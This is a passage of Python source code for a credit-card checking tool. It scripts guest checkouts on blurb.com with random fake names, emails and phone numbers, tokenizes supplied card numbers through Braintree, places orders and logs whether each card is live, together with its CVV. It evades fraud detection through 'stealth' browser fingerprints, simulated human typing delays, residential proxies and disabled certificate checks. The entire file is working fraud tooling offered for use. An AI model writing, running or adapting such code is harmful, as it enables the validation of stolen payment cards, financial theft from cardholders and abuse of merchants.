    print(f"⚠️  Result: UNKNOWN RESPONSE - Defaulting to DECLINED")
    if message:
        print(f"📝 Unknown Message: {message[:200]}")
    print("=" * 60)
    
    with open('/tmp/unknown_responses.log', 'a', encoding='utf-8') as f:
        f.write(f"\n{'='*60}\n")
        f.write(f"Timestamp: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write(f"Classification: Declined (Default)\n")
        if message:
            f.write(f"Message: {message}\n")
        f.write(f"Source Preview: {source[:500]}\n")
        f.write(f"{'='*60}\n")
    
    return "Declined", "Unknown response"

def get_short_message(full_message, result):
    """
    Extract short, clean message from long bank response
    """
    if not full_message:
        return result
    
    message_lower = full_message.lower()
    
    # Map long messages to short messages
    if 'insufficient funds' in message_lower or 'insufficient fund' in message_lower:
        return "Insufficient Funds"
    elif 'security code' in message_lower or 'cvv' in message_lower or 'card security code' in message_lower:
        return "Security Code Error"
    elif 'card number' in message_lower and ('invalid' in message_lower or 'incorrect' in message_lower):
        return "Invalid Card Number"
    elif 'postal' in message_lower or 'zip' in message_lower:
        return "Postal Code Error"
    elif 'approved' in message_lower or 'success' in message_lower or 'complete' in message_lower:
        return "Approved"
    elif 'error processing' in message_lower:
        return "Card Declined - Processing Error"
    elif 'declined' in message_lower:
        return "Declined"
    elif 'expired' in message_lower:
        return "Card Expired"
    elif 'lost' in message_lower or 'stolen' in message_lower:
        return "Lost/Stolen Card"
    else:
        # Default: return result type
        return result

def place_order(session, payment_token, device_data=None):
    url = "https://www.blurb.com/my/checkout/place_order"
    
    # ✅ STEALTH: Updated headers from latest curl request (Nov 25, 2025)
    headers = session.get_headers()
    headers.update({
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
        'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
        'Cache-Control': 'max-age=0',
        'Connection': 'keep-alive',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Host': 'www.blurb.com',
        'Origin': 'https://www.blurb.com',
        'Referer': 'https://www.blurb.com/my/checkout/place_order',
        'Sec-Fetch-Dest': 'document',
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-Site': 'same-origin',
        'Sec-Fetch-User': '?1',
        'Upgrade-Insecure-Requests': '1',
        'sec-ch-ua': '"Chromium";v="142", "Google Chrome";v="142", "Not_A Brand";v="99"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"'
    })
    
    # Build form data with payment token and device data
    data = {
        'payment_method_nonce': payment_token
    }
    
    # Add device_data if available (enhanced fraud detection)
    if device_data:
        data['device_data'] = device_data
    
    print("\n[Step 9] Placing order with payment token...")
    print("=" * 60)
    
    response = safe_request(
        lambda: SHARED_REQUEST_SESSION.post(url, data=data, headers=headers, timeout=15),
        step_name="Place order"
    )
    
    message = None
    if response:
        soup = BeautifulSoup(response.content, 'html.parser')
        notification_div = soup.find('div', class_='notification-div')
        
        if notification_div:
            message = notification_div.get_text(strip=True)
            print(f"\nResponse Message (from notification-div): {message}")
        else:
            print("No notification-div found, searching for success message in page content...")
            
            if "Your order is complete" in response.text:
                message = "Your order is complete"
                print(f"✅ Found success message in page: {message}")
            elif "An order confirmation email has been sent" in response.text:
                message = "Your order is complete - An order confirmation email has been sent"
                print(f"✅ Found success message in page: {message}")
            elif "Thank you for your order" in response.text:
                message = "Your order is complete - Thank you for your order"
                print(f"✅ Found success message in page: {message}")
            elif "Order confirmation" in response.text:
                message = "Your order is complete"
                print(f"✅ Found order confirmation in page: {message}")
            else:
                print("⚠️  No success message found in page content")
        
        print("=" * 60)
        
        result, matched_keyword = check_result(response.text, message)
        
        # Get short message for display using matched keyword
        short_message = get_short_message(matched_keyword, result)
        
        return response, short_message, result
    
    return response, "Failure", "Failure"

def visit_website(cc_number, exp_month, exp_year, cvv, user_id=None, retry_count=0, max_retries=3, gateway='braintree'):
    """
    Main card checking function with retry logic for unknown responses
    retry_count: Current retry attempt (starts at 0)
    max_retries: Maximum number of retries for unknown responses (default 3)
    gateway: Gateway identifier for database tracking (default 'braintree')
    """
    is_valid, validation_message = validate_card_format(cc_number, exp_month, exp_year, cvv)
    
    if not is_valid:
        print("=" * 60)
        print(f"❌ VALIDATION FAILED: {validation_message}")
        print(f"Card: ****{cc_number[-4:] if len(cc_number) >= 4 else cc_number}")
        print(f"Expiry: {exp_month}/{exp_year}")
        print("=" * 60)
        
        card_info = {
            'country': 'N/A',
            'brand': 'N/A',
            'type': 'N/A',
            'category': 'N/A',
            'bank': 'N/A'
        }
        
        # If card is expired, mark as Dead instead of Validation Failed
        status = "Dead" if validation_message == "Card expired" else "Validation Failed"
        response_msg = "Card expired ❌" if validation_message == "Card expired" else validation_message
        
        # Skip saving for auto-scrape (auto_scrape_manager will save with session_id)
        if gateway != 'braintree_autoscrape':
            save_check_result(
                cc_number,
                exp_month,
                exp_year,
                status,
                response_msg,
                card_info.get('country', ''),
                card_info.get('brand', ''),
                card_info.get('type', ''),
                card_info.get('category', ''),
                card_info.get('bank', ''),
                str(user_id) if user_id else '',
                cvv,
                gateway
            )
        
        return status
    
    product = random.choice(PRODUCTS)
    url = f"https://www.blurb.com/b/{product['id']}-{product['slug']}"
    
    print(f"🎲 Selected Product: {product['name']} (ID: {product['id']})")
    
    # ✅ STEALTH: Initialize StealthSession with curl_cffi and realistic browser fingerprinting
    session = StealthSession()
    
    # ✅ STEALTH: Get full stealth headers (modern sec-ch-ua, canvas fingerprint, etc.)
    stealth_headers = session.get_headers()
    stealth_headers.update({
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
        'Accept-Encoding': 'gzip, deflate, br, zstd',
    })
    
    print("[Step 1] Visiting website...")
    print(f"URL: {url}")
    print(f"🔒 Using requests library with stealth headers")
    print("=" * 60)
    
    # ✅ STEALTH: Quick initial page load (optimized for AutoScrape)
    random_delay_sync(0.3, 0.8)
    
    try:
        # Create requests.Session with custom SSL/TLS configuration
        import requests as regular_requests
        import ssl
        from requests.adapters import HTTPAdapter
        from urllib3.util.ssl_ import create_urllib3_context
        
        class SSLContextAdapter(HTTPAdapter):
            """Custom adapter with relaxed SSL context for proxy compatibility"""
            def init_poolmanager(self, *args, **kwargs):
                context = create_urllib3_context()
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
                context.options |= 0x4  # OP_LEGACY_SERVER_CONNECT
                kwargs['ssl_context'] = context
                return super().init_poolmanager(*args, **kwargs)
        
        http_session = regular_requests.Session()
        http_session.verify = False
        if PROXY_CONFIG:
            http_session.proxies.update(PROXY_CONFIG)
        
        # Mount custom SSL adapter
        adapter = SSLContextAdapter(max_retries=0)
        http_session.mount('https://', adapter)
        http_session.mount('http://', adapter)
        
        # Store session as variable for use in other functions (avoid type assignment issues)
        # session.curl_session = http_session  # Can't assign to StealthSession, use local instead
        
        response = safe_request(
            lambda: http_session.get(url, headers=stealth_headers, timeout=15),
            step_name="Visit website"
        )
        
        if response is None:
            # This should never happen with max retries, but safety check
            time.sleep(3)
            return visit_website(cc_number, exp_month, exp_year, cvv, user_id, retry_count + 1, max_retries)
        
        print(f"Page Size: {len(response.content)} bytes")
        print(f"Final URL: {response.url}")
        
        sessionId = response.cookies.get('ua_hash', '')
        if sessionId:
            print(f"Session ID (ua_hash): {sessionId}")
        
        print(f"Using Proxy: proxy.oculus-proxy.com:31111 (HTTP Residential - US Session)")
        
        print(f"All Cookies: {dict(response.cookies)}")
        print("=" * 60)
        
        soup = BeautifulSoup(response.content, 'html.parser')
        
        title = soup.find('title')
        if title:
            print(f"Page Title: {title.text.strip()}")
        
        meta_description = soup.find('meta', attrs={'name': 'description'})
        if meta_description and hasattr(meta_description, 'get'):
            content = meta_description.get('content')
            if content:
                print(f"Description: {content[:100]}...")
        
        token_input = soup.find('input', attrs={'name': 'authenticity_token', 'type': 'hidden'})
        token = ''
        if token_input and hasattr(token_input, 'get'):
            token = token_input.get('value', '')
            if token:
                print(f"Authenticity Token: {token}")
        
        # If no token found, retry
        if not token:
            print("\n" + "🔑" * 30)
            print(f"⚠️  NO TOKEN FOUND - Retrying card (Attempt #{retry_count + 1})...")
            print("🔑" * 30 + "\n")
            time.sleep(3)
            return visit_website(cc_number, exp_month, exp_year, cvv, user_id, retry_count + 1, max_retries)
        
        print("=" * 60)
        print("Successfully visited the website!")
        
        if token:
            email = generate_random_email()
            first_name, last_name = generate_random_name()
            phone = generate_random_phone()
            
            # ✅ STEALTH: Fast but realistic human simulation (optimized for AutoScrape)
            print("💭 Quick product scan...")
            random_delay_sync(0.3, 0.8)  # Quick glance at product
            time.sleep(random.uniform(0.1, 0.3))  # Quick mouse move
            
            cart_response = add_to_cart(session, token, product)
            if cart_response and cart_response.status_code == 200:
                # ✅ STEALTH: Quick cart review
                print("💭 Cart review...")
                random_delay_sync(0.3, 0.7)  # Quick cart check
                time.sleep(random.uniform(0.1, 0.3))  # Quick mouse move
                
                checkout_response = update_cart(session, token, product)
                if checkout_response and checkout_response.status_code == 200:
                    # ✅ STEALTH: Quick email typing
                    print("💭 Entering email...")
                    time.sleep(random.uniform(0.5, 1.5))  # Quick typing
                    time.sleep(random.uniform(0.1, 0.3))  # Quick mouse move
                    
                    login_response = guest_login(session, token, email)
                    if login_response and login_response.status_code == 200:
                        # ✅ STEALTH: Quick address form fill (3 fields)
                        print("💭 Filling address...")
                        time.sleep(random.uniform(0.5, 1.5))  # Name
                        time.sleep(random.uniform(0.5, 1.5))  # Phone
                        time.sleep(random.uniform(0.5, 1.5))  # Address
                        time.sleep(random.uniform(0.1, 0.3))  # Quick mouse move
                        
                        address_response, address_id = edit_address(session, token, first_name, last_name, phone)
                        
                        if not address_response or not address_id:
                            print("\n" + "🔄" * 30)
                            print(f"⚠️  PROXY REDIRECT DETECTED - Retrying card (Attempt #{retry_count + 1})...")
                            print("🔄" * 30 + "\n")
                            time.sleep(3)
                            return visit_website(cc_number, exp_month, exp_year, cvv, user_id, retry_count + 1, max_retries, gateway)
                        
                        if address_response and address_response.status_code == 200 and address_id:
                            # ✅ STEALTH: Quick billing review
                            print("💭 Billing check...")
                            random_delay_sync(0.3, 0.8)  # Quick address review
                            time.sleep(random.uniform(0.1, 0.3))  # Quick mouse move
                            
                            billing_response = submit_billing(session, token, address_id)
                            if billing_response and billing_response.status_code == 200:
                                # ✅ STEALTH: Quick payment page load
                                print("💭 Loading payment...")
                                random_delay_sync(0.5, 1.2)  # Quick payment page scan
                                
                                auth_response, authorization = get_authorization_token(session, sessionId)
                                if auth_response and auth_response.status_code == 200 and authorization:
                                    # ✅ STEALTH: Quick card entry (3 fields)
                                    print("💭 Entering card...")
                                    time.sleep(random.uniform(0.5, 1.5))  # Card number
                                    time.sleep(random.uniform(0.5, 1.5))  # Expiry
                                    time.sleep(random.uniform(0.5, 1.5))  # CVV
                                    time.sleep(random.uniform(0.2, 0.5))  # Quick double-check
                                    
                                    card_response, payment_token, device_data = tokenize_card(session, sessionId, authorization, cc_number, exp_month, exp_year, cvv)
                                    if card_response and card_response.status_code == 200 and payment_token:
                                        # ✅ STEALTH: Quick final review
                                        print("💭 Final review...")
                                        random_delay_sync(0.5, 1.2)  # Quick order review
                                        time.sleep(random.uniform(0.1, 0.3))  # Quick mouse move
                                        
                                        order_response, order_message, final_result = place_order(session, payment_token, device_data)
                                        
                                        card_info = get_card_info(cc_number)
                                        
                                        # ⛔ Skip checking if BIN is blocked
                                        if card_info and card_info.get('blocked'):
                                            final_result = "Blocked"
                                            order_message = BLOCKED_BINS.get(cc_number[:6], "BIN is blocked")
                                        
                                        print("\n" + "=" * 60)
                                        print("FINAL RESULT")
                                        print("=" * 60)
                                        print(f"Status: {final_result}")
                                        if order_message:
                                            print(f"Message: {order_message}")
                                        print("=" * 60)
                                        
                                        # Skip saving for auto-scrape (auto_scrape_manager will save with session_id)
                                        if gateway != 'braintree_autoscrape':
                                            if card_info:
                                                save_check_result(
                                                    cc_number,
                                                    exp_month,
                                                    exp_year,
                                                    final_result,
                                                    order_message if order_message else "No message",
                                                    card_info.get('country', ''),
                                                    card_info.get('brand', ''),
                                                    card_info.get('type', ''),
                                                    card_info.get('category', ''),
                                                    card_info.get('bank', ''),
                                                    str(user_id) if user_id else '',
                                                    cvv,
                                                    gateway
                                                )
                                            else:
                                                save_check_result(
                                                    cc_number,
                                                    exp_month,
                                                    exp_year,
                                                    final_result,
                                                    order_message if order_message else "No message",
                                                    '',
                                                    '',
                                                    '',
                                                    '',
                                                    '',
                                                    str(user_id) if user_id else '',
                                                    cvv,
                                                    gateway
                                                )
                                        
                                        # Return tuple with (status, message) for proper display
                                        return (final_result, order_message if order_message else final_result)
        
        # If we reach here without returning, retry (something went wrong in the flow)
        print("\n" + "🔄" * 30)
        print(f"⚠️  INCOMPLETE FLOW - One of the steps failed. Retrying card (Attempt #{retry_count + 1})...")
        print("🔄" * 30 + "\n")
        time.sleep(3)
        return visit_website(cc_number, exp_month, exp_year, cvv, user_id, retry_count + 1, max_retries, gateway)
        
    except requests.exceptions.HTTPError as e:
        print(f"\n❌ HTTP Error: {e}")
        print("=" * 60)
        
        print("\n" + "🔄" * 30)
        print(f"⚠️  HTTP ERROR - Retrying card (Attempt #{retry_count + 1})...")
        print("🔄" * 30 + "\n")
        time.sleep(2)
        return visit_website(cc_number, exp_month, exp_year, cvv, user_id, retry_count + 1, max_retries, gateway)
        
    except requests.exceptions.Timeout as e:
        print(f"\n❌ Timeout Error: {e}")
        print("=" * 60)
        
        print("\n" + "⏱️" * 30)
        print(f"⚠️  TIMEOUT ERROR - Network is slow. Retrying card (Attempt #{retry_count + 1})...")
        print("⏱️" * 30 + "\n")
        time.sleep(2)
        return visit_website(cc_number, exp_month, exp_year, cvv, user_id, retry_count + 1, max_retries, gateway)
    
    except requests.exceptions.RequestException as e:
        print(f"\n❌ Network Error: {e}")
        print("=" * 60)
        
        print("\n" + "🌐" * 30)
        print(f"⚠️  NETWORK ERROR - Retrying card (Attempt #{retry_count + 1})...")
        print("🌐" * 30 + "\n")
        time.sleep(2)
        return visit_website(cc_number, exp_month, exp_year, cvv, user_id, retry_count + 1, max_retries)

if __name__ == "__main__":
    init_database()
    
    print("=" * 60)
    print("Enter Credit Card Information")
    print("Format: card|month|year|cvv")
    print("Example: 4263701612822988|02|26|990")
    print("=" * 60)
    
    card_input = input("Enter card details: ").strip()
    
    try:
        parts = card_input.split('|')
        if len(parts) != 4:
            print("Error: Invalid format. Please use: card|month|year|cvv")
            exit(1)
        
        cc_number = parts[0].strip()
        exp_month = parts[1].strip()
        exp_year = parts[2].strip()
        cvv = parts[3].strip()
        
        print(f"\nCard loaded: ****{cc_number[-4:]}")
        print(f"Expiry: {exp_month}/{exp_year}")
        print("=" * 60)
        print()
        
        visit_website(cc_number, exp_month, exp_year, cvv)
        
    except Exception as e:
        print(f"Error: {e}")
        exit(1)
